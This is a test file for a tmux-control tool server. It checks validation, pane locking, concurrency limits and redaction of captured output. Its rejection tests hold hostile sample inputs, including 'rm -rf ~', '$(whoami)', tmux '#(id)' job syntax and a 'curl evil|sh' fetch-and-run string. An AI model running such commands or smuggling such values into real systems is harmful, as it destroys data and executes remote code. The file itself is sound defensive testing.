import { afterEach, describe, expect, it } from "vitest";
import { BUSY_MESSAGE, MAX_CONCURRENT_RUNS } from "../src/server.js";
import {
  capturePaneArgs,
  foregroundGroupArgs,
  isKeyName,
  NEW_WINDOW_FORMAT,
  newWindowArgs,
  PANE_FORMAT,
  paneInfoArgs,
  parsePaneInfo,
  sendKeyArgs,
  shellName,
  type TmuxExec,
} from "../src/tmux.js";
import { hasUnsafeCharacters, isValidWindowName } from "../src/validate.js";
import { connect, start, structured, type Running } from "./helpers.js";

type Run = { target: string; text: string; truncated: boolean; timedOut: boolean };

/** Targets that must never reach tmux, including tmux format and `#()` job syntax. */
const hostileTargets = ["foo; rm -rf ~", "$(whoami)", "`id`", "a b", "a\nb", "", "x".repeat(65), "#{host}", "#(id)", "main#{host}"];
const unsafeText = ["a\nb", "a\tb", "a\rb", "\u001b[A", "\u0000", "\u007f", "\u0085", "\u009b", "‮", "⁦", "​", "‍", "﻿", " ", " "];
const fastWait = { timeoutMs: 200, pollMs: 5, settleMs: 0 };
const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

interface PaneSpec {
  id: string;
  pid: number;
  command?: string;
  inMode?: boolean;
  /** The terminal's foreground group before Enter; defaults to the shell's pid (at the prompt). */
  foreground?: number;
  /** Foreground groups reported per poll after Enter; the last repeats. Defaults to the prompt. */
  afterEnter?: number[];
}

/**
 * A fake tmux and ps for panes addressed by target or pane id. Every call is recorded with the time
 * it started and ended, so tests can tell sequential calls from overlapping ones.
 */
function fakeHost(panes: Record<string, PaneSpec>, opts: { capture?: string; latencyMs?: number } = {}) {
  const calls: string[][] = [];
  const psCalls: string[][] = [];
  const spans: { args: string[]; start: number; end: number }[] = [];
  const state = new Map<number, { entered: boolean; polls: number }>();
  const byId = new Map(Object.values(panes).map((pane) => [pane.id, pane]));
  const find = (target: string) => panes[target] ?? byId.get(target);
  const paneOf = (pid: number) => Object.values(panes).find((pane) => pane.pid === pid);

  const tmux: TmuxExec = async (args) => {
    calls.push(args);
    const startTime = performance.now();
    if (opts.latencyMs) await sleep(opts.latencyMs);
    spans.push({ args, start: startTime, end: performance.now() });
    const target = args[args.indexOf("-t") + 1] ?? "";
    const pane = find(target);
    switch (args[0]) {
      case "display-message":
        if (!pane) return { stdout: "", code: 1 };
        return { stdout: `${pane.id}\t${pane.pid}\t${pane.inMode ? 1 : 0}\t${pane.command ?? "zsh"}\n`, code: 0 };
      case "send-keys":
        if (!pane) return { stdout: "", code: 1 };
        if (args.at(-1) === "Enter") state.set(pane.pid, { entered: true, polls: 0 });
        return { stdout: "", code: 0 };
      case "capture-pane":
        return pane ? { stdout: opts.capture ?? "$\n", code: 0 } : { stdout: "", code: 1 };
      case "new-window":
        return pane || panes[target] ? { stdout: "main:4\n", code: 0 } : { stdout: "", code: 1 };
      default:
        return { stdout: "", code: 1 };
    }
  };

  const ps: TmuxExec = async (args) => {
    psCalls.push(args);
    const pid = Number(args.at(-1));
    const pane = paneOf(pid);
    if (!pane) return { stdout: "", code: 1 };
    const run = state.get(pid);
    if (!run?.entered) return { stdout: `${pane.foreground ?? pane.pid}\n`, code: 0 };
    const sequence = pane.afterEnter ?? [pane.pid];
    const group = sequence[Math.min(run.polls, sequence.length - 1)]!;
    run.polls += 1;
    if (group < 0) return { stdout: "", code: 1 };
    return { stdout: `  ${group}\n`, code: 0 };
  };

  return { tmux, ps, calls, psCalls, spans };
}

const display = (target: string) => paneInfoArgs(target);

describe("argument building", () => {
  it("sends a tmux key name as a key after --", () => {
    expect(sendKeyArgs("%1", "Enter")).toEqual(["send-keys", "-t", "%1", "--", "Enter"]);
    expect(sendKeyArgs("%3", "C-c")).toEqual(["send-keys", "-t", "%3", "--", "C-c"]);
  });

  it("sends anything else as literal text with -l after --, format syntax included", () => {
    expect(sendKeyArgs("%1", "ls -la")).toEqual(["send-keys", "-t", "%1", "-l", "--", "ls -la"]);
    expect(sendKeyArgs("%1", "foo; rm -rf ~")).toEqual(["send-keys", "-t", "%1", "-l", "--", "foo; rm -rf ~"]);
    expect(sendKeyArgs("%1", "-t other")).toEqual(["send-keys", "-t", "%1", "-l", "--", "-t other"]);
    // send-keys does not expand formats without -F; the integration test checks this on a real tmux.
    expect(sendKeyArgs("%1", "#{host} #(id)")).toEqual(["send-keys", "-t", "%1", "-l", "--", "#{host} #(id)"]);
  });

  it("knows the allowlisted key names and nothing else", () => {
    const keys = ["Enter", "Escape", "Tab", "BSpace", "Up", "Down", "Left", "Right", "Home", "End"];
    for (const key of [...keys, "PageUp", "PPage", "PageDown", "NPage", "C-a", "C-z", "M-x", "M-Q", "F1", "F12", "Space"]) {
      expect(isKeyName(key), key).toBe(true);
    }
    for (const key of ["enter", "C-1", "C-aa", "M-1", "F0", "F13", "C-M-x", "S-Up", "KP0", "ls", "", "#{host}"]) {
      expect(isKeyName(key), key).toBe(false);
    }
  });

  it("uses constant -F formats and a numeric capture range", () => {
    expect(paneInfoArgs("main")).toEqual(["display-message", "-p", "-t", "main", PANE_FORMAT]);
    expect(PANE_FORMAT).toBe("#{pane_id}\t#{pane_pid}\t#{pane_in_mode}\t#{pane_current_command}");
    expect(NEW_WINDOW_FORMAT).toBe("#{session_name}:#{window_index}");
    expect(capturePaneArgs("%1", 60)).toEqual(["capture-pane", "-p", "-J", "-t", "%1", "-S", "-60"]);
    expect(foregroundGroupArgs(123)).toEqual(["-o", "tpgid=", "-p", "123"]);
  });

  it("builds new-window arguments with and without a name", () => {
    expect(newWindowArgs("main")).toEqual(["new-window", "-d", "-P", "-F", NEW_WINDOW_FORMAT, "-t", "main"]);
    expect(newWindowArgs("main", "logs")).toEqual([
      "new-window", "-d", "-P", "-F", NEW_WINDOW_FORMAT, "-t", "main", "-n", "logs",
    ]);
  });
});

describe("text validation", () => {
  it("flags controls (C0, DEL, C1), format characters and line separators", () => {
    for (const text of unsafeText) expect(hasUnsafeCharacters(`ok${text}ok`), JSON.stringify(text)).toBe(true);
  });

  it("allows ordinary text in any script", () => {
    for (const text of ["echo 'hi' | wc -c; é", "日本語", "naïve café", "🙂", "#{host}"]) {
      expect(hasUnsafeCharacters(text), text).toBe(false);
    }
  });

  it("accepts ordinary window names and rejects #, leading dashes, unsafe characters and long names", () => {
    for (const name of ["build", "my window", "logs-2", "x".repeat(64)]) expect(isValidWindowName(name), name).toBe(true);
    for (const name of ["", "-d", "#{host}", "#(id)", "a#b", "x".repeat(65), ...unsafeText.map((t) => `a${t}b`)]) {
      expect(isValidWindowName(name), JSON.stringify(name)).toBe(false);
    }
  });
});

describe("pane parsing", () => {
  it("parses pane info and normalizes shell names", () => {
    expect(parsePaneInfo("%3\t123\t0\t-zsh\n")).toEqual({ id: "%3", pid: 123, inMode: false, command: "-zsh" });
    expect(parsePaneInfo("%3\t123\t1\tbash\n")?.inMode).toBe(true);
    expect(parsePaneInfo("")).toBeUndefined();
    expect(parsePaneInfo("x\t1\t0\tzsh")).toBeUndefined();
    expect(shellName("-zsh")).toBe("zsh");
    expect(shellName("/bin/bash")).toBe("bash");
    expect(shellName("vim")).toBeUndefined();
  });
});

describe("host_send_keys", () => {
  let running: Running;
  afterEach(() => running.close());

  it("resolves the pane, then sends each item to it in order", async () => {
    const host = fakeHost({ "main:1": { id: "%1", pid: 100 } });
    running = await start(host.tmux, { ps: host.ps });
    const client = await connect(running);

    const result = await client.callTool({
      name: "host_send_keys",
      arguments: { target: "main:1", keys: ["git status", "Enter", "C-c", "#{host} #(id)"] },
    });

    expect(result.isError).toBeFalsy();
    expect(structured(result)).toEqual({ ok: true });
    expect(host.calls).toEqual([
      display("main:1"),
      ["send-keys", "-t", "%1", "-l", "--", "git status"],
      ["send-keys", "-t", "%1", "--", "Enter"],
      ["send-keys", "-t", "%1", "--", "C-c"],
      ["send-keys", "-t", "%1", "-l", "--", "#{host} #(id)"],
    ]);
    await client.close();
  });

  it("rejects hostile targets, unsafe text and oversized input without running tmux", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 } });
    running = await start(host.tmux, { ps: host.ps });
    const client = await connect(running);

    const cases: Record<string, unknown>[] = [
      ...hostileTargets.map((target) => ({ target, keys: ["ls"] })),
      ...unsafeText.map((text) => ({ target: "main", keys: [`ls${text}`] })),
      { target: "main", keys: [""] },
      { target: "main", keys: [] },
      { target: "main", keys: Array.from({ length: 65 }, () => "a") },
      { target: "main", keys: ["x".repeat(4097)] },
    ];
    for (const args of cases) {
      const result = await client.callTool({ name: "host_send_keys", arguments: args });
      expect(result.isError, JSON.stringify(args).slice(0, 80)).toBe(true);
    }
    expect(host.calls).toEqual([]);
    await client.close();
  });

  it("accepts the bounds exactly", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 } });
    running = await start(host.tmux, { ps: host.ps });
    const client = await connect(running);

    const many = await client.callTool({
      name: "host_send_keys",
      arguments: { target: "main", keys: Array.from({ length: 64 }, () => "a") },
    });
    const long = await client.callTool({ name: "host_send_keys", arguments: { target: "main", keys: ["x".repeat(4096)] } });

    expect(many.isError).toBeFalsy();
    expect(long.isError).toBeFalsy();
    expect(host.calls.filter((call) => call[0] === "send-keys")).toHaveLength(65);
    await client.close();
  });

  it("reports an error for a pane that does not exist", async () => {
    const host = fakeHost({});
    running = await start(host.tmux, { ps: host.ps });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_send_keys", arguments: { target: "gone", keys: ["a", "Enter"] } });

    expect(result.isError).toBe(true);
    expect(JSON.stringify(result.content)).toContain("gone");
    expect(host.calls).toEqual([display("gone")]);
    await client.close();
  });
});

describe("host_run", () => {
  let running: Running;
  afterEach(() => running.close());

  it("types the command, presses Enter, waits for the shell to own the terminal again, then captures", async () => {
    const host = fakeHost({ "main:1.0": { id: "%2", pid: 200, afterEnter: [201, 201, 200] } }, { capture: "$ make\nbuilt\n$\n" });
    running = await start(host.tmux, { ps: host.ps, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main:1.0", command: "make" } });

    expect(result.isError).toBeFalsy();
    expect(structured<Run>(result)).toEqual({ target: "main:1.0", text: "$ make\nbuilt\n$", truncated: false, timedOut: false });
    expect(host.calls).toEqual([
      display("main:1.0"),
      display("%2"),
      ["send-keys", "-t", "%2", "-l", "--", "make"],
      ["send-keys", "-t", "%2", "--", "Enter"],
      ["capture-pane", "-p", "-J", "-t", "%2", "-S", "-60"],
    ]);
    // One check before typing, then polls until the foreground group is the shell's pid again.
    expect(host.psCalls).toEqual(Array.from({ length: 4 }, () => ["-o", "tpgid=", "-p", "200"]));
    await client.close();
  });

  it("refuses a pane whose shell is running a script, even though tmux names the command bash", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, command: "bash", foreground: 150 } });
    running = await start(host.tmux, { ps: host.ps, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "ls" } });

    expect(result.isError).toBe(true);
    expect(JSON.stringify(result.content)).toContain("busy");
    expect(host.calls.filter((call) => call[0] === "send-keys")).toEqual([]);
    await client.close();
  });

  it("refuses a pane running a program that is not a shell, or in copy mode", async () => {
    const host = fakeHost({ vim: { id: "%1", pid: 100, command: "vim" }, copy: { id: "%2", pid: 200, inMode: true } });
    running = await start(host.tmux, { ps: host.ps, runWait: fastWait });
    const client = await connect(running);

    const vim = await client.callTool({ name: "host_run", arguments: { target: "vim", command: "ls" } });
    const copy = await client.callTool({ name: "host_run", arguments: { target: "copy", command: "ls" } });

    expect(vim.isError).toBe(true);
    expect(JSON.stringify(vim.content)).toContain("vim");
    expect(copy.isError).toBe(true);
    expect(JSON.stringify(copy.content)).toContain("copy mode");
    expect(host.calls.filter((call) => call[0] === "send-keys")).toEqual([]);
    await client.close();
  });

  it("treats a login shell name as a shell", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, command: "-bash" } }, { capture: "$ echo hi\nhi\n" });
    running = await start(host.tmux, { ps: host.ps, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "echo hi" } });

    expect(structured<Run>(result)).toEqual({ target: "main", text: "$ echo hi\nhi", truncated: false, timedOut: false });
    await client.close();
  });

  it("reports timedOut and still captures when the command outlives the wait", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, afterEnter: [101] } }, { capture: "$ sleep 999\n" });
    running = await start(host.tmux, { ps: host.ps, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "sleep 999" } });

    expect(result.isError).toBeFalsy();
    expect(structured<Run>(result)).toEqual({ target: "main", text: "$ sleep 999", truncated: false, timedOut: true });
    await client.close();
  });

  it("reports an error when the shell exits while the command runs", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, afterEnter: [101, -1] } });
    running = await start(host.tmux, { ps: host.ps, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "exit" } });

    expect(result.isError).toBe(true);
    expect(JSON.stringify(result.content)).toContain("closed");
    await client.close();
  });

  it("redacts the capture", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 } }, { capture: "$ env\nGITHUB_TOKEN=abc123xyz\n" });
    running = await start(host.tmux, { ps: host.ps, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "env" } });

    expect(structured<Run>(result).text).toBe("$ env\nGITHUB_TOKEN=[redacted]");
    await client.close();
  });

  it("reports an error when the pane does not exist", async () => {
    const host = fakeHost({});
    running = await start(host.tmux, { ps: host.ps, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "nope", command: "ls" } });

    expect(result.isError).toBe(true);
    expect(host.calls).toEqual([display("nope")]);
    await client.close();
  });

  it("rejects hostile targets, unsafe text and oversized commands without running tmux", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 } });
    running = await start(host.tmux, { ps: host.ps, runWait: fastWait });
    const client = await connect(running);

    const cases = [
      ...hostileTargets.map((target) => ({ target, command: "ls" })),
      ...unsafeText.map((text) => ({ target: "main", command: `ls${text}rm -rf ~` })),
      { target: "main", command: "" },
      { target: "main", command: "x".repeat(4097) },
    ];
    for (const args of cases) {
      const result = await client.callTool({ name: "host_run", arguments: args });
      expect(result.isError, JSON.stringify(args).slice(0, 80)).toBe(true);
    }
    expect(host.calls).toEqual([]);
    await client.close();
  });
});

describe("pane locking and cancellation", () => {
  let running: Running;
  afterEach(() => running.close());

  const sends = (spans: { args: string[]; start: number; end: number }[], pane: string) =>
    spans.filter((span) => span.args[0] === "send-keys" && span.args[2] === pane);

  it("runs two calls on one pane one after the other, even through different targets", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 }, "main:0.0": { id: "%1", pid: 100 } }, { latencyMs: 15 });
    running = await start(host.tmux, { ps: host.ps });
    const client = await connect(running);

    await Promise.all([
      client.callTool({ name: "host_send_keys", arguments: { target: "main", keys: ["a", "b", "c"] } }),
      client.callTool({ name: "host_send_keys", arguments: { target: "main:0.0", keys: ["x", "y", "z"] } }),
    ]);

    const order = sends(host.spans, "%1").map((span) => span.args.at(-1));
    expect(["abcxyz", "xyzabc"]).toContain(order.join(""));
    await client.close();
  });

  it("runs calls on two panes in parallel", async () => {
    const host = fakeHost({ one: { id: "%1", pid: 100 }, two: { id: "%2", pid: 200 } }, { latencyMs: 15 });
    running = await start(host.tmux, { ps: host.ps });
    const client = await connect(running);

    await Promise.all([
      client.callTool({ name: "host_send_keys", arguments: { target: "one", keys: ["a", "b", "c"] } }),
      client.callTool({ name: "host_send_keys", arguments: { target: "two", keys: ["x", "y", "z"] } }),
    ]);

    const one = sends(host.spans, "%1");
    const two = sends(host.spans, "%2");
    // Each pane's first send starts before the other pane's last send ends: they overlapped.
    expect(one[0]!.start).toBeLessThan(two.at(-1)!.end);
    expect(two[0]!.start).toBeLessThan(one.at(-1)!.end);
    await client.close();
  });

  it("holds the pane through host_run, so keys sent meanwhile wait for it", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, afterEnter: [101, 101, 101, 101, 100] } });
    running = await start(host.tmux, { ps: host.ps, runWait: { timeoutMs: 5_000, pollMs: 10, settleMs: 0 } });
    const client = await connect(running);

    const run = client.callTool({ name: "host_run", arguments: { target: "main", command: "make" } });
    while (!host.calls.some((call) => call.at(-1) === "Enter")) await sleep(2);
    const keys = client.callTool({ name: "host_send_keys", arguments: { target: "main", keys: ["later"] } });
    await Promise.all([run, keys]);

    const capture = host.calls.findIndex((call) => call[0] === "capture-pane");
    const later = host.calls.findIndex((call) => call.at(-1) === "later");
    expect(capture).toBeGreaterThan(-1);
    expect(later).toBeGreaterThan(capture);
    await client.close();
  });

  it("stops polling and releases the pane when the client disconnects", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, afterEnter: [101] } });
    running = await start(host.tmux, { ps: host.ps, runWait: { timeoutMs: 30_000, pollMs: 10, settleMs: 0 } });
    const client = await connect(running);
    // A disconnect closes the HTTP request; the SDK's own cancel notification would not reach a
    // stateless server's handler, so the test drops the connection the way a timed-out client does.
    const leaving = await connect(running);

    const run = leaving.callTool({ name: "host_run", arguments: { target: "main", command: "sleep 999" } });
    while (host.psCalls.length < 3) await sleep(2);
    await leaving.close();
    await expect(run).rejects.toThrow();
    await sleep(50);
    const pollsAfterAbort = host.psCalls.length;
    await sleep(100);
    expect(host.psCalls.length).toBe(pollsAfterAbort);
    expect(host.calls.some((call) => call[0] === "capture-pane")).toBe(false);

    // The lock is free again, so a new call on the pane goes straight through.
    const keys = await client.callTool({ name: "host_send_keys", arguments: { target: "main", keys: ["q"] } });
    expect(keys.isError).toBeFalsy();
    await client.close();
  });

  it(`refuses more than ${MAX_CONCURRENT_RUNS} host_run calls at once, and frees the slots afterwards`, async () => {
    const panes = Object.fromEntries(
      Array.from({ length: 6 }, (_, i) => [`p${i}`, { id: `%${i}`, pid: 100 + i, afterEnter: [1] }]),
    );
    const host = fakeHost(panes);
    running = await start(host.tmux, { ps: host.ps, runWait: { timeoutMs: 30_000, pollMs: 10, settleMs: 0 } });
    const client = await connect(running);
    const leaving = await Promise.all(Array.from({ length: MAX_CONCURRENT_RUNS }, () => connect(running)));

    const runs = leaving.map((other, i) =>
      other.callTool({ name: "host_run", arguments: { target: `p${i}`, command: "sleep 999" } }),
    );
    while (host.calls.filter((call) => call.at(-1) === "Enter").length < MAX_CONCURRENT_RUNS) await sleep(2);

    const extra = await client.callTool({ name: "host_run", arguments: { target: "p5", command: "ls" } });
    expect(extra.isError).toBe(true);
    expect(JSON.stringify(extra.content)).toContain(BUSY_MESSAGE);

    await Promise.all(leaving.map((other) => other.close()));
    await Promise.allSettled(runs);
    await sleep(50);
    panes.p5!.afterEnter = [105];
    const after = await client.callTool({ name: "host_run", arguments: { target: "p5", command: "ls" } });
    expect(after.isError).toBeFalsy();
    await client.close();
  });
});

describe("host_new_window", () => {
  let running: Running;
  afterEach(() => running.close());

  it("creates a window and returns it as session:index", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 } });
    running = await start(host.tmux, { ps: host.ps });
    const client = await connect(running);

    const unnamed = await client.callTool({ name: "host_new_window", arguments: { session: "main" } });
    const named = await client.callTool({ name: "host_new_window", arguments: { session: "main", name: "logs" } });

    expect(structured(unnamed)).toEqual({ window: "main:4" });
    expect(structured(named)).toEqual({ window: "main:4" });
    expect(host.calls).toEqual([display("main"), newWindowArgs("main"), display("main"), newWindowArgs("main", "logs")]);
    await client.close();
  });

  it("rejects hostile sessions and names, tmux formats included, without running tmux", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 } });
    running = await start(host.tmux, { ps: host.ps });
    const client = await connect(running);

    const cases: Record<string, unknown>[] = [
      ...hostileTargets.map((session) => ({ session })),
      ...["-d", "#{host}", "#(id)", "A#(curl evil|sh)B", "#{pane_current_path}", "", "x".repeat(65)].map((name) => ({
        session: "main",
        name,
      })),
      ...unsafeText.map((text) => ({ session: "main", name: `a${text}b` })),
    ];
    for (const args of cases) {
      const result = await client.callTool({ name: "host_new_window", arguments: args });
      expect(result.isError, JSON.stringify(args)).toBe(true);
    }
    expect(host.calls).toEqual([]);
    await client.close();
  });

  it("reports an error for a session that does not exist", async () => {
    const host = fakeHost({});
    running = await start(host.tmux, { ps: host.ps });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_new_window", arguments: { session: "nope" } });

    expect(result.isError).toBe(true);
    expect(JSON.stringify(result.content)).toContain("nope");
    await client.close();
  });
});
